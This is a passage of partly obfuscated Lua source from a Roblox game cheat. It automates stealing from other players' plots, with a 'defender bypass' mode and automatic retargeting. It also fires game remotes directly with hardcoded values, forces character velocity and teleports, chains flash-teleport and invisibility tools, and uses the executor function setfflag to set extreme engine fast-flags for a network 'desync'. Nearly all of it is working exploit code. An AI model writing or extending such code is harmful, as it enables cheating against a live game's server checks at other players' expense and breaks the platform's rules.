            pcall(callback, localPlayer2)
          end
          if nativeHolding then
            pcall(function()
              prompt:InputHoldEnd()
            end)
          end
        end
        if #callbacks.trigger == 0 then
          pcall(function()
            prompt.MaxActivationDistance = originalMax
            prompt.RequiresLineOfSight = originalLineOfSight
          end)
        end
        if state2.nativeStealProgress == operation then
          state2.nativeStealProgress = nil
        end
        if not ok then
          state2.lastStealError = result
          return false
        end
        return result == true
      end
      actions.autoSteal = (function(run)
        return function(prompt)
          local mode = actions.getAutoStealMode()
          if mode == "priority" or mode == "best" or mode == "nearest" then
            return actions.holdAutoStealPrompt(prompt, mode)
          end
          local result = table.pack(pcall(run, prompt))
          if not result[1] then
            local cleanup = state2.autoStealCleanups and state2.autoStealCleanups[prompt]
            if cleanup then
              pcall(cleanup)
            end
            if prompt then
              v_541[prompt] = nil
            end
            state2.lastStealError = result[2]
            return false
          end
          return table.unpack(result, 2, result.n)
        end
      end)(function(instance10)
        if not instance10 or not instance10.Parent or v_541[instance10] then
          return false
        end
        local attemptMode = actions.getAutoStealMode()
        if not attemptMode then
          return false
        end
        local defenderBypass = attemptMode == "defender"
        local publicGrab = attemptMode == "public"
        local function attemptEnabled()
          return actions._cf225() and actions.getAutoStealMode() == attemptMode
        end
        local character3 = localPlayer2.Character
        local v_550 = actions.resolvePromptCallbacks(instance10)
        if not v_550 then
          return false
        end
        v_541[instance10] = true
        local num_39 = 1.3
        local num_40 = 2.6
        local v_551 = tick()
        local v_552 = instance10
        local v_553 = v_550
        local v_554 = 999
        local flag_30 = false
        local flag_31 = false
        local v_555 = nil
        local v_556 = nil
        local function fn_125()
          local v_557 = actions.getCharacterRoot()
          if not v_557 then
            return math.huge
          end
          local v_558 = fn_118(v_552)
          if not v_558 then
            return math.huge
          end
          return (v_557.Position - v_558).Magnitude
        end
        local function fn_126()
          if v_552.Parent and fn_125() <= v_554 and actions._cf227(v_552) then
            if v_555 and not defenderBypass then
              local v_559 = actions.getCharacterRoot()
              local humanoid2 = character3:FindFirstChildOfClass("Humanoid")
              if v_556 < tick() then
                v_555 = nil
              elseif v_559 and humanoid2 then
                local v_560 = v_559.Position
                  - Vector3.new(0, humanoid2.HipHeight + v_559.Size.Y * 0.5, 0)
                if (v_559.Position - v_555).Magnitude <= 0.5 or (v_560 - v_555).Magnitude <= 0.5 then
                  flag_30 = true
                  v_555 = nil
                end
              end
            end
            return true
          end
          flag_30 = false
          flag_31 = false
          return false
        end
        local function fn_127()
          local parent3 = v_552
          while parent3 and parent3.Parent ~= plots do
            parent3 = parent3.Parent
          end
          if not parent3 then
            return nil
          end
          local name2 = parent3.Name
          local v_561 = fn_121()[name2]
          v_561 = v_561 and v_561.Owner
          return v_561 ~= localPlayer2 and v_561 or nil
        end
        local v_562 = fn_127()
        local connection4 = players2.PlayerRemoving:Connect(function(p_394)
          if
            p_394 == v_562
            and running2
            and attemptEnabled()
            and localPlayer2.Character == character3
            and fn_126()
          then
            flag_30 = true
            flag_31 = true
          end
        end)
        local v_563 = tbl_55.get("Tools/Flash/Effects")
        local v_565 = v_563
          and v_563.OnClientEvent:Connect(function(p_395, target8, target9)
            if
              defenderBypass
              or p_395 ~= localPlayer2
              or not running2
              or not attemptEnabled()
              or localPlayer2.Character ~= character3
              or not v_552.Parent
            then
              return
            end
            if
              typeof(target8) ~= "CFrame"
              or typeof(target9) ~= "CFrame"
              or (target9.Position - target8.Position).Magnitude <= 0.5
            then
              return
            end
            local position14 = target9.Position
            local num_41 = 0.22
            local v_564 = tick() + num_41
            v_555 = position14
            v_556 = v_564
            fn_126()
          end)
        local function fn_128()
          if defenderBypass and not flag_31 then
            return false
          end
          if not (v_552.Parent and #v_553.trigger > 0) then
            return false
          end
          while true do
            local v_566 = num_39 - (tick() - v_551)
            if v_566 <= 0 then
              if not (v_552.Parent and #v_553.trigger > 0) then
                return false
              end
              if
                settings._c0ce5e59534c
                and localPlayer2:GetAttribute("Stealing") == nil
                and (not actions.canUseStealTech or actions.canUseStealTech(v_552))
              then
                actions.ragdollAction()
                if not (running2 and attemptEnabled() and localPlayer2.Character == character3 and v_552.Parent) then
                  return false
                end
              elseif
                settings.autoGiantPotion
                and localPlayer2:GetAttribute("GiantPotion") == nil
                and (not actions.canUseStealTech or actions.canUseStealTech(v_552))
              then
                actions._cf235()
              end
              while
                running2
                and attemptEnabled()
                and localPlayer2.Character == character3
                and v_552.Parent
              do
                if defenderBypass and not flag_31 then
                  return false
                end
                local v_567 = num_40 - (tick() - v_551)
                if v_567 < 0 then
                  return false
                end
                local humanoid3 = character3:FindFirstChildOfClass("Humanoid")
                if not humanoid3 or humanoid3.Health <= 0 then
                  return false
                end
                if
                  publicGrab
                  and (not v_552.Enabled or not fn_117(v_552) or not v_552:IsDescendantOf(world2))
                then
                  return false
                end
                local v_568 = localPlayer2:GetAttribute("GiantPotion") ~= nil
                local v_569 = actions._cf231()
                if
                  not (localPlayer2:GetAttribute("BlockTools") == true or v_569 > 0)
                  and (v_568 or not actions._cf233(humanoid3))
                then
                  if fn_125() > 999 or not actions._cf227(v_552) then
                    return false
                  end
                  for _, el_73 in ipairs(v_553.trigger) do
                    task.spawn(el_73)
                  end
                  return true
                end
                local v_570 = v_567 <= 0
                local v_571
                if v_570 then
                  v_571 = v_570
                else
                  v_571 = math.max(v_569, v_568 and 0 or actions._cf232())
                    > v_567
                end
                if v_571 then
                  return false
                end
                task.wait(math.min(v_567, 0.03))
              end
              return false
            else
              task.wait(math.min(v_566, 0.2))
              if not (v_552.Parent and attemptEnabled() and localPlayer2.Character == character3) then
                break
              end
            end
          end
          return false
        end
        local function fn_129()
          if state2.autoStealCleanups then
            state2.autoStealCleanups[instance10] = nil
          end
          connection4:Disconnect()
          if v_565 then
            v_565:Disconnect()
          end
          v_555 = nil
          local flag_32 = false
          flag_30 = false
          flag_31 = flag_32
          v_541[v_552] = nil
        end
        state2.autoStealCleanups = state2.autoStealCleanups or setmetatable({}, { __mode = "k" })
        state2.autoStealCleanups[instance10] = fn_129
        local function fn_130()
          if flag_30 and fn_126() then
            return false
          end
          if state2.priorityAttempt then
            return false
          end
          local v_572 = actions.targetSelection()
          local v_573 = v_572 and v_572.prompt
          if not v_573 or v_573 == v_552 or not v_573.Parent or v_541[v_573] then
            return false
          end
          local v_574 = actions.getCharacterRoot()
          local v_575 = fn_118(v_573)
          if not (v_574 and v_575) then
            return false
          end
          local magnitude4 = (v_574.Position - v_575).Magnitude
          if publicGrab then
            if fn_125() <= magnitude4 then
              return false
            end
          else
            if 999 < magnitude4 then
              return false
            end
            if not (attemptMode == "best") and magnitude4 >= fn_125() - 0.5 then
              return false
            end
          end
          local v_576 = actions.resolvePromptCallbacks(v_573)
          if not v_576 or #v_576.trigger == 0 then
            return false
          end
          v_541[v_552] = nil
          v_552 = v_573
          v_553 = v_576
          flag_30 = false
          flag_31 = false
          v_555 = nil
          v_562 = fn_127()
          v_541[v_552] = true
          if state2.steal.active then
            state2.steal.name = v_572.displayName or state2.steal.name
          end
          return true
        end
        for _, el_74 in ipairs(v_550.hold) do
          task.spawn(el_74)
        end
        local v_577 = actions.getCharacterRoot()
        local v_578 = fn_118(v_552)
        local v_579 = not defenderBypass and v_577 and v_578
        if v_579 then
          v_579 = (v_577.Position - v_578).Magnitude <= 999
        end
        if v_579 and actions._cf227(v_552) then
          local v_580 = tick() - v_551
          local v_581 = num_39 - v_580
          if num_40 - 0 < v_580 + v_581 then
            v_581 = math.max(num_40 - 0 - v_580, 0)
          end
          if v_581 > 0 then
            task.wait(v_581)
          end
          if
            v_552.Parent
            and attemptEnabled()
            and localPlayer2.Character == character3
            and actions._cf227(v_552)
          then
            local v_582 = fn_128()
            fn_129()
            return v_582
          end
        end
        local v_583 = v_551
        local v_584 = publicGrab
        local num_42 = 1.3
        num_42 = v_584 and num_42
        if not num_42 then
          local num_43 = tonumber(fn_124())
          num_42 = 1.3
          num_42 = num_43 or num_42
        end
        if num_42 < num_39 then
          num_42 = 1.3
        elseif num_40 - 0 < num_42 then
          do
            num_42 = num_40 - 0
          end
        end
        local v_585 = v_583 + num_42
        local function fn_131()
          return publicGrab and 0 or 0.3
        end
        local function fn_132(p_396)
          if defenderBypass then
            return flag_31
          end
          return flag_30 or tick() - p_396 >= fn_131()
        end
        local v_586 = nil
        while tick() < v_585 do
          if not attemptEnabled() or localPlayer2.Character ~= character3 then
            fn_129()
            return false
          end
          if fn_130() then
            v_586 = nil
          end
          if fn_126() then
            v_586 = v_586 or tick()
            if fn_132(v_586) then
              local v_587 = fn_128()
              fn_129()
              return v_587
            end
          else
            v_586 = nil
          end
          task.wait()
        end
        local v_588 = fn_126() and v_586 or nil
        local flag_33
        while true do
          flag_33 = false
          if running2 then
            if attemptEnabled() then
              if localPlayer2.Character == character3 then
                if fn_130() then
                  v_588 = nil
                end
                if v_552.Parent then
                  if tick() - v_583 >= num_40 - 0 then
                    if fn_126() then
                      flag_33 = fn_128()
                    end
                    break
                  elseif fn_126() then
                    v_588 = v_588 or tick()
                    if fn_132(v_588) then
                      flag_33 = fn_128()
                      break
                    else
                      task.wait()
                      continue
                    end
                  else
                    v_588 = nil
                    task.wait()
                    continue
                  end
                end
              end
            end
            break
          else
            break
          end
        end
        fn_129()
        return flag_33
      end)
    end
    actions.autoSteal = (function(run)
      return function(prompt)
        if flag_27 then
          return false
        end
        state2.autoStealInFlight = (state2.autoStealInFlight or 0) + 1
        local result = table.pack(pcall(run, prompt))
        state2.autoStealInFlight = math.max(0, state2.autoStealInFlight - 1)
        if not result[1] then
          state2.lastStealError = result[2]
          return false
        end
        return table.unpack(result, 2, result.n)
      end
    end)(actions.autoSteal)
    actions.autoSteal = profiler:Wrap("Auto steal", actions.autoSteal, "elapsed")
    local rec_18 = { REF = Vector3.new(-328, -6, 157) }
    local rec_19 = { REF = Vector3.new(-321, -7, -31) }
    actions._cf236 = function()
      local v_589 = actions._cf207()[1]
      if not v_589 then
        return rec_18
      end
      local plotSign2 = v_589:FindFirstChild("PlotSign")
      local position15
      if plotSign2 and plotSign2:IsA("BasePart") then
        position15 = plotSign2.Position
      else
        position15 = v_589:FindFirstChildWhichIsA("BasePart")
        position15 = position15 and position15.Position
      end
      if not position15 then
        return rec_18
      end
      return (position15 - rec_18.REF).Magnitude < (position15 - rec_19.REF).Magnitude and rec_18 or rec_19
    end
    actions._cf237 = function(podiumNames, routePairs)
      local selected = nil
      local bestDistance = math.huge
      local bestOrder = math.huge
      for _, plot in ipairs(actions.enemyPlotLookup()) do
        local podiums = plot:FindFirstChild("AnimalPodiums")
        if podiums then
          for order, name in ipairs(podiumNames or { "1", "10" }) do
            local podium = podiums:FindFirstChild(name)
            local claim = podium and podium:FindFirstChild("Claim")
            local main = claim and claim:FindFirstChild("Main")
            local prompt = podium and actions._cf210(podium)
            local position = main and main.Position
            if position and prompt and prompt.Parent then
              local distance = math.huge
              local routePair
              if routePairs then
                for _, pair in ipairs(routePairs) do
                  local candidate = (position - pair.p).Magnitude
                  if candidate < distance then
                    distance = candidate
                    routePair = pair
                  end
                end
              else
                local root = actions.getCharacterRoot()
                distance = root and (root.Position - position).Magnitude or math.huge
              end
              if distance < bestDistance or distance == bestDistance and order < bestOrder then
                selected = {
                  position = position,
                  podiumPos = fn_118(prompt) or position,
                  prompt = prompt,
                  base = podium:FindFirstChild("Base"),
                  routePair = routePair,
                  plot = plot,
                  podium = podium,
                }
                bestDistance = distance
                bestOrder = order
              end
            end
          end
        end
      end
      return selected
    end
    actions._cf238 =
      { "Flying Carpet", "Cupid's Wings", "Witch's Broom", "Waverider", "Santa's Sleigh", "Carpet", "Skeleton Dragon" }
    actions._cf239 = { Carpet = true }
    for _, el_77 in ipairs(actions._cf238) do
      actions._cf239[el_77] = true
    end
    actions._cf240 = function(p_398)
      if not p_398 then
        return nil
      end
      local v_596 = settings.flyTool
      if v_596 and v_596 ~= "" and v_596 ~= "Auto" then
        local v_597 = p_398:FindFirstChild(v_596)
        if v_597 then
          return v_597
        end
      end
      for _, el_78 in ipairs(actions._cf238) do
        local v_598 = p_398:FindFirstChild(el_78)
        if v_598 then
          return v_598
        end
      end
      return nil
    end
    actions._cf241 = function()
      return settings.carpetOn == true and actions._cf240(localPlayer2.Character) ~= nil
    end
    actions._cf242 = function()
      local character4 = localPlayer2.Character
      local v_599 = character4 and character4:FindFirstChildOfClass("Humanoid")
      local backpack = localPlayer2:FindFirstChild("Backpack")
      if not v_599 then
        return
      end
      for _, el_79 in ipairs(actions._cf238) do
        if character4 and character4:FindFirstChild(el_79) then
          return
        end
      end
      local v_600 = settings.flyTool
      if v_600 and v_600 ~= "" and v_600 ~= "Auto" and backpack then
        local v_601 = backpack:FindFirstChild(v_600)
        if v_601 then
          actions.equipTool(v_599, v_601)
          return
        end
      end
      for _, el_80 in ipairs(actions._cf238) do
        local v_602 = backpack and backpack:FindFirstChild(el_80)
        if v_602 then
          actions.equipTool(v_599, v_602)
          return
        end
      end
    end
    actions.fastMovement = function()
      local character5 = localPlayer2.Character
      if not character5 then
        return false
      end
      if state2.fastMoveBusy then
        return false
      end
      local humanoid4 = character5:FindFirstChildOfClass("Humanoid")
      local backpack2 = localPlayer2:FindFirstChild("Backpack")
      if not humanoid4 then
        return false
      end
      local v_603 = character5:FindFirstChild("Grapple Hook")
        or backpack2 and backpack2:FindFirstChild("Grapple Hook")
      if not (v_603 and v_603:IsA("Tool")) then
        return false
      end
      local v_604 = v_603:GetAttribute("CooldownTime")
      if type(v_604) == "number" and v_604 > 0 then
        return false
      end
      local grappleUseRemote2 = state2.grappleUseRemote
      if not grappleUseRemote2 then
        grappleUseRemote2 = tbl_55.get("GrappleUse")
        if grappleUseRemote2 then
          state2.grappleUseRemote = grappleUseRemote2
        end
      end
      local useItemRemote2 = state2.useItemRemote
      if not (grappleUseRemote2 or useItemRemote2) then
        return false
      end
      state2.fastMoveBusy = true
      local function fn_135()
        if not actions.equipTool(humanoid4, v_603) then
          return false
        end
        local v_605 = os.clock() + 2
        while v_603.Parent ~= character5 and os.clock() < v_605 do
          task.wait()
        end
        if v_603.Parent ~= character5 or not actions._cf198(character5, v_603) then
          return false
        end
        if grappleUseRemote2 then
          local humanoidRootPart = character5:FindFirstChild("HumanoidRootPart")
          local v_606 = humanoidRootPart and humanoidRootPart.Position or Vector3.zero
          local function fn_133()
            grappleUseRemote2:FireServer(0.33552958170573, v_606)
          end
          fn_133()
        else
          local function fn_134()
            useItemRemote2:FireServer(0.23073854446411)
          end
          fn_134()
        end
        local v_607 = os.clock() + 1.5
        while os.clock() < v_607 do
          local v_608 = v_603:GetAttribute("CooldownTime")
          if type(v_608) == "number" and v_608 > 0 then
            state2.fastMoveHideUntil = tick() + v_608 + 0.2
            if state2.fastMoveHideSweep then
              task.defer(function()
                state2.fastMoveHideSweep()
              end)
            end
            if v_603.Parent == character5 then
              actions._cf242(v_603)
            end
            return true
          end
          task.wait(0.15)
        end
        return false
      end
      local v_609 = fn_135()
      state2.fastMoveBusy = false
      return v_609 == true
    end
    actions.fastMovement = profiler:Wrap("Fast movement", actions.fastMovement, "elapsed")
    actions._cf243 = function()
      if settings._c0ce5e59534c then
        task.spawn(actions.ragdollAction)
        return
      end
      if not settings.semiGiant then
        return
      end
      local character6 = localPlayer2.Character
      character6 = character6 and character6:FindFirstChildOfClass("Humanoid")
      if not character6 then
        return
      end
      local character7 = localPlayer2.Character
      local backpack3 = localPlayer2:FindFirstChild("Backpack")
      backpack3 = character7 and character7:FindFirstChild("Grief Shield")
        or backpack3 and backpack3:FindFirstChild("Grief Shield")
      if backpack3 then
        if not actions.equipTool(character6, backpack3) then
          return
        end
        local startedAt8 = os.clock()
        while backpack3.Parent ~= character7 and os.clock() - startedAt8 < 1 do
          task.wait()
        end
        task.wait()
        if not actions.activateTool(backpack3) then
          return
        end
        task.wait(0.03)
      end
      local character8 = localPlayer2.Character
      local backpack4 = localPlayer2:FindFirstChild("Backpack")
      character8 = character8 and character8:FindFirstChild("Giant Potion")
        or backpack4 and backpack4:FindFirstChild("Giant Potion")
      if character8 then
        if not actions.equipTool(character6, character8) then
          return
        end
        actions.activateTool(character8)
      end
    end
    actions._cf244 = function()
      local character9 = localPlayer2.Character
      local v_610 = character9 and character9:FindFirstChildOfClass("Humanoid")
      if not v_610 then
        return false
      end
      local backpack5 = localPlayer2:FindFirstChild("Backpack")
      local v_611 = character9 and character9:FindFirstChild("Grief Shield")
        or backpack5 and backpack5:FindFirstChild("Grief Shield")
      if v_611 then
        if not actions.equipTool(v_610, v_611) then
          return false
        end
        local startedAt9 = os.clock()
        while v_611.Parent ~= character9 and os.clock() - startedAt9 < 1 do
          task.wait()
        end
        task.wait()
        if not actions.activateTool(v_611) then
          return false
        end
        task.wait(0.03)
      end
      local character10 = localPlayer2.Character
      local backpack6 = localPlayer2:FindFirstChild("Backpack")
      character10 = character10 and character10:FindFirstChild("Giant Potion")
        or backpack6 and backpack6:FindFirstChild("Giant Potion")
      if character10 then
        if not actions.equipTool(v_610, character10) then
          return false
        end
        return actions.activateTool(character10)
      end
      return character10 ~= nil
    end
    actions._cf235 = function()
      if settings._c0ce5e59534c then
        task.spawn(actions.ragdollAction)
        return
      end
      actions._cf244()
    end
    do
      local startedAt10 = -math.huge
      local v_612 = setmetatable({}, { __mode = "k" })
      local onT362 = function(p_399)
        if v_612[p_399] or not p_399:IsA("Tool") or p_399.Name ~= "Giant Potion" then
          return
        end
        v_612[p_399] = true
        trackConnection2(p_399.Activated:Connect(function()
          if
            localPlayer2:GetAttribute("BlockTools") == true
            or localPlayer2:GetAttribute("GiantPotion") ~= nil
          then
            return
          end
          startedAt10 = os.clock()
        end))
      end
      local function fn_136(p_400)
        if not p_400 then
          return
        end
        for _, el_81 in ipairs(p_400:GetChildren()) do
          onT362(el_81)
        end
        trackConnection2(p_400.ChildAdded:Connect(onT362))
      end
      fn_136(localPlayer2:FindFirstChild("Backpack"))
      fn_136(localPlayer2.Character)
      trackConnection2(localPlayer2.CharacterAdded:Connect(function(p_401)
        startedAt10 = -math.huge
        fn_136(p_401)
      end))
      trackConnection2(localPlayer2.ChildAdded:Connect(function(p_402)
        if p_402:IsA("Backpack") then
          fn_136(p_402)
        end
      end))
      actions.isGiantPotionActive = function()
        if localPlayer2:GetAttribute("GiantPotion") ~= nil then
          return true
        end
        local num_44 = 0.5
        return os.clock() - startedAt10 < num_44
      end
    end
    actions.toolAction = function(p_403, p_404)
      local character11 = localPlayer2.Character
      local v_613 = character11 and character11:FindFirstChildOfClass("Humanoid")
      if not v_613 then
        return false
      end
      local backpack7 = localPlayer2:FindFirstChild("Backpack")
      local v_614 = character11:FindFirstChild(p_403)
        or backpack7 and backpack7:FindFirstChild(p_403)
      if not (v_614 and v_614:IsA("Tool")) then
        return false
      end
      if v_614.Parent ~= character11 then
        actions.equipTool(v_613, v_614)
        local v_615 = os.clock() + (p_404 or 0.45)
        while v_614.Parent ~= character11 and os.clock() < v_615 do
          task.wait()
        end
      end
      if v_614.Parent ~= character11 then
        return false
      end
      return actions.activateTool(v_614)
    end
    actions.toolAction = profiler:Wrap("Tool action", actions.toolAction, "elapsed")
    actions._cf246 = function()
      if state2.flashInvisBusy then
        return
      end
      state2.flashInvisBusy = true
      task.spawn(function()
        pcall(function()
          local char = localPlayer2.Character
          local hum = char and char:FindFirstChildOfClass("Humanoid")
          local bp = localPlayer2:FindFirstChild("Backpack")
          if not (char and hum) then
            return
          end
          local flashTool = char:FindFirstChild("Flash Teleport") or (bp and bp:FindFirstChild("Flash Teleport"))
          if flashTool and flashTool:IsA("Tool") then
            if flashTool.Parent ~= char then
              hum:EquipTool(flashTool)
              local deadline = os.clock() + 0.45
              while flashTool.Parent ~= char and os.clock() < deadline do
                task.wait()
              end
            end
            if flashTool.Parent == char then
              --// Yield 2 frames for teleport controller parameters
              runService3.RenderStepped:Wait()
              runService3.RenderStepped:Wait()
              actions.activateTool(flashTool)
            end
          end
          task.wait(0.22)
          char = localPlayer2.Character
          hum = char and char:FindFirstChildOfClass("Humanoid")
          bp = localPlayer2:FindFirstChild("Backpack")
          if not (char and hum) then
            return
          end
          local invisTool = char:FindFirstChild("Invisibility Cloak")
            or (bp and bp:FindFirstChild("Invisibility Cloak"))
          if invisTool and invisTool:IsA("Tool") then
            if invisTool.Parent ~= char then
              hum:EquipTool(invisTool)
              local deadline = os.clock() + 0.45
              while invisTool.Parent ~= char and os.clock() < deadline do
                task.wait()
              end
            end
            if invisTool.Parent == char then
              runService3.Heartbeat:Wait()
              if not actions.activateTool(invisTool) then
                local invisRemote = tbl_55 and tbl_55.get and tbl_55.get("a4dfd6ca-a49f-45da-8d79-ea40a3c0733b")
                if invisRemote then
                  invisRemote:FireServer()
                end
              end
            end
          end
        end)
        state2.flashInvisBusy = false
      end)
    end
    do
      local v_616 = game.PlaceId == 99606176102979
      local function fn_137(instance11, p_405)
        if not (instance11 and instance11.Parent) then
          return false
        end
        if not v_616 then
          instance11.AssemblyLinearVelocity = p_405
          return true
        end
        return (
          protectedCall(function()
            instance11:ApplyImpulse(instance11.AssemblyMass * (p_405 - instance11.AssemblyLinearVelocity))
          end)
        )
      end
      actions._cf247 = function(p_406, p_407)
        return fn_137(p_406, p_407)
      end
      actions._cf248 = fn_137
    end
    actions.stopRootVelocity = function(root)
      if not root or not root.Parent then
        return false
      end
      root.AssemblyLinearVelocity = Vector3.zero
      root.AssemblyAngularVelocity = Vector3.zero
      return true
    end
    local fn_138, fn_139, fn_140
    do
      local tbl_72 = {}
      fn_138 = function(p_408)
        local v_617 = tbl_72[p_408]
        if v_617 and v_617.hrp then
          actions.stopRootVelocity(v_617.hrp)
        end
        tbl_72[p_408] = nil
      end
      local function fn_141()
        for _, el_82 in pairs(tbl_72) do
          if el_82.hrp then
            actions.stopRootVelocity(el_82.hrp)
          end
        end
        table.clear(tbl_72)
      end
      fn_139 = function(p_409)
        local v_618 = tbl_72[p_409]
        local v_619 = v_618 ~= nil
        if v_619 then
          local timestamp = v_618.t
          v_619 = os.clock() - timestamp < 0.25
        end
        return v_619
      end
      fn_140 = function(p_410, instance12, p_411, p_412)
        if not (instance12 and instance12.Parent) then
          fn_138(p_410)
          return false
        end
        local function fn_142()
          actions._cf247(
            instance12,
            p_412 and p_411
              or Vector3.new(p_411.X, instance12.AssemblyLinearVelocity.Y, p_411.Z),
            p_412
          )
        end
        fn_142()
        tbl_72[p_410] = { hrp = instance12, t = os.clock() }
        return true
      end
      actions._cf250 = fn_138
      actions._cf251 = fn_141
    end
    actions._cf252 = function()
      fn_138("speed")
      fn_138("carpet")
      local character12 = localPlayer2.Character
      local v_620 = character12 and character12:FindFirstChild("HumanoidRootPart")
      if not v_620 then
        return
      end
      local function fn_143()
        actions._cf248(v_620, Vector3.new(0, math.min(v_620.AssemblyLinearVelocity.Y, 0), 0), true)
      end
      fn_143()
    end
    actions._cf253 = function(p_413)
      local v_621 = settings.carpetOn == true
      settings.carpetOn = p_413 and true or false
      if settings.carpetOn and settings._0b0b102fa328 and localPlayer2:GetAttribute("Stealing") == nil then
        actions._cf242()
      elseif v_621 and not settings.carpetOn then
        actions._cf252()
      end
    end
    local fn_144
    do
      local v_622 = RaycastParams.new()
      v_622.FilterType = Enum.RaycastFilterType.Exclude
      v_622.IgnoreWater = true
      local function fn_145(target10, p_414, p_415)
        if os.clock() - (state2.laserPartsT or -100) > 3 then
          state2.laserPartsT = os.clock()
          local tbl_73 = {}
          if plots then
            for _, el_83 in ipairs(plots:GetChildren()) do
              local laser = el_83:FindFirstChild("Laser")
              if laser then
                for _, el_84 in ipairs(laser:GetDescendants()) do
                  if el_84:IsA("BasePart") then
                    tbl_73[#tbl_73 + 1] = el_84
                  end
                end
              end
            end
          end
          state2.laserParts = tbl_73
        end
        local tbl_74 = { localPlayer2.Character }
        local v_623 = ipairs
        local v_624 = state2.laserParts or {}
        for _, el_85 in v_623(v_624) do
          if el_85.Parent and not el_85.CanCollide then
            tbl_74[#tbl_74 + 1] = el_85
          end
        end
        v_622.FilterDescendantsInstances = tbl_74
        for idx_27 = #p_414, p_415, -1 do
          local v_625 = p_414[idx_27]
          local v_626 = workspace:Raycast(target10.Position, v_625 - target10.Position, v_622)
          if not v_626 or (v_626.Position - v_625).Magnitude <= 4 then
            return idx_27
          end
        end
        return p_415
      end
      fn_144 = function(target11, p_416, p_417)
        if #p_416 == 0 then
          return
        end
        p_417 = p_417 and 400 or 175
        local getSwapPauseUntil = function()
          return tick() < (state2.swapPauseUntil or 0)
        end
        local function fn_146()
          if not getSwapPauseUntil() then
            return false
          end
          if target11 and target11.Parent then
            if
              not fn_140("walk", target11, Vector3.new(0, target11.AssemblyLinearVelocity.Y, 0))
            then
              actions._cf248(target11, Vector3.new(0, target11.AssemblyLinearVelocity.Y, 0))
            end
          end
          while getSwapPauseUntil() and target11 and target11.Parent and running2 do
            task.wait()
          end
          return true
        end
        actions._cf242()
        local v_627 = fn_110 and fn_110() or nil
        local huge6 = math.huge
        local num_45 = 1
        for idx_28 = 1, #p_416 do
          local magnitude6 = (target11.Position - p_416[idx_28]).Magnitude
          if magnitude6 < huge6 then
            huge6 = magnitude6
            num_45 = idx_28
          end
        end
        local flag_34
        while true do
          if num_45 <= #p_416 and target11 and target11.Parent and running2 then
            fn_146()
            local v_628 = fn_145(target11, p_416, num_45)
            local v_629 = p_416[v_628]
            local v_630 = tick()
            while true do
              local v_631 = target11 and target11.Parent and running2
              flag_34 = false
              if v_631 then
                if fn_146() then
                  flag_34 = true
                  break
                else
                  local v_632 = v_629 - target11.Position
                  local position16 = Vector3.new(v_632.X, 0, v_632.Z)
                  if not (position16.Magnitude < 6) then
                    if not (tick() - v_630 > 6) then
                      local unit2 = position16.Unit
                      local position17 = Vector3.new(
                        unit2.X * p_417,
                        target11.AssemblyLinearVelocity.Y,
                        unit2.Z * p_417
                      )
                      if not fn_140("walk", target11, position17) then
                        actions._cf248(target11, position17)
                      end
                      task.wait()
                      continue
                    end
                  end
                end
              end
              break
            end
            if flag_34 then
              if target11 and target11.Parent and running2 then
                fn_138("walk")
                actions._cf248(target11, Vector3.new(0, 0, 0))
                local huge7 = math.huge
                for idx_29 = 1, #p_416 do
                  local magnitude7 = (target11.Position - p_416[idx_29]).Magnitude
                  if magnitude7 < huge7 then
                    huge7 = magnitude7
                    num_45 = idx_29
                  end
                end
                actions._cf242()
                continue
              end
            else
              if target11 and target11.Parent then
                fn_138("walk")
                actions._cf248(target11, Vector3.new(0, 0, 0))
                target11.CFrame = CFrame.new(v_629)
              end
              if not getSwapPauseUntil() then
                actions._cf242()
              end
              num_45 = v_628 + 1
              continue
            end
          end
          break
        end
        if v_627 then
          local function fn_147()
            v_627:Enable()
          end
          fn_147()
        end
      end
    end
    do
      local rec_21 = {
        GameNetPVHeaderRotationalVelocityZeroCutoffExponent = -5000,
        LargeReplicatorWrite5 = true,
        LargeReplicatorEnabled9 = true,
        AngularVelocityLimit = 360,
        TimestepArbiterVelocityCriteriaThresholdTwoDt = 2147483646,
        S2PhysicsSenderRate = 15000,
        DisableDPIScale = true,
        MaxDataPacketPerSend = 2147483647,
        PhysicsSenderMaxBandwidthBps = 20000,
        TimestepArbiterHumanoidLinearVelThreshold = 21,
        MaxMissedWorldStepsRemembered = -2147483648,
        PlayerHumanoidPropertyUpdateRestrict = true,
        SimDefaultHumanoidTimestepMultiplier = 0,
        StreamJobNOUVolumeLengthCap = 2147483647,
        DebugSendDistInSteps = -2147483648,
        GameNetDontSendRedundantNumTimes = 1,
        CheckPVLinearVelocityIntegrateVsDeltaPositionThresholdPercent = 1,
        CheckPVDifferencesForInterpolationMinVelThresholdStudsPerSecHundredth = 1,
        LargeReplicatorSerializeRead3 = true,
        ReplicationFocusNouExtentsSizeCutoffForPauseStuds = 2147483647,
        CheckPVCachedVelThresholdPercent = 10,
        CheckPVDifferencesForInterpolationMinRotVelThresholdRadsPerSecHundredth = 1,
        GameNetDontSendRedundantDeltaPositionMillionth = 1,
        InterpolationFrameVelocityThresholdMillionth = 5,
        StreamJobNOUVolumeCap = 2147483647,
        InterpolationFrameRotVelocityThresholdMillionth = 5,
        CheckPVCachedRotVelThresholdPercent = 10,
        WorldStepMax = 30,
        InterpolationFramePositionThresholdMillionth = 5,
        TimestepArbiterHumanoidTurningVelThreshold = 1,
        SimOwnedNOUCountThresholdMillionth = 2147483647,
        GameNetPVHeaderLinearVelocityZeroCutoffExponent = -5000,
        NextGenReplicatorEnabledWrite4 = true,
        TimestepArbiterOmegaThou = 1073741823,
        MaxAcceptableUpdateDelay = 1,
        LargeReplicatorSerializeWrite4 = true,
      }
      local v_633 = setfflag
      local function fn_148(p_418)
        return p_418
      end
      local function fn_149()
        if not v_633 then
          return
        end
        for k_39, el_86 in pairs(rec_21) do
          local v_634 = tostring
          xpcall(v_633, fn_148, tostring(k_39), v_634(el_86))
        end
      end
      actions._cf254 = function()
        if state2.desyncReady then
          return
        end
        fn_149()
        state2.desyncReady = true
        actions._cf255()
      end
    end
    task.spawn(function()
      while running2 do
        task.wait(0.5)
        if settings.autoResetDesync and not state2.desyncReady then
          actions._cf254()
        end
      end
    end)
    local v_635, flag_35, fn_150
    do
      local function fn_151()
        local transform = CFrame.new(
          -336.355286,
          -5.10107088,
          17.2327671,
          -0.999883354,
          -2.76150569e-08,
          0.0152716246,
          -2.88224964e-08,
          1,
          -7.88441525e-08,
          -0.0152716246,
          -7.9275118e-08,
          -0.999883354
        )
        return Vector3.new(
          transform.LookVector.X + transform.RightVector.X * -0.1,
          0,
          transform.LookVector.Z + transform.RightVector.Z * -0.1
        ).Unit
      end
      local v_636 = fn_151()
      local function fn_152()
        local transform2 = CFrame.new(
          -336.942902,
          -5.10106993,
          99.3276443,
          0.999914348,
          -3.63984611e-08,
          0.0130875716,
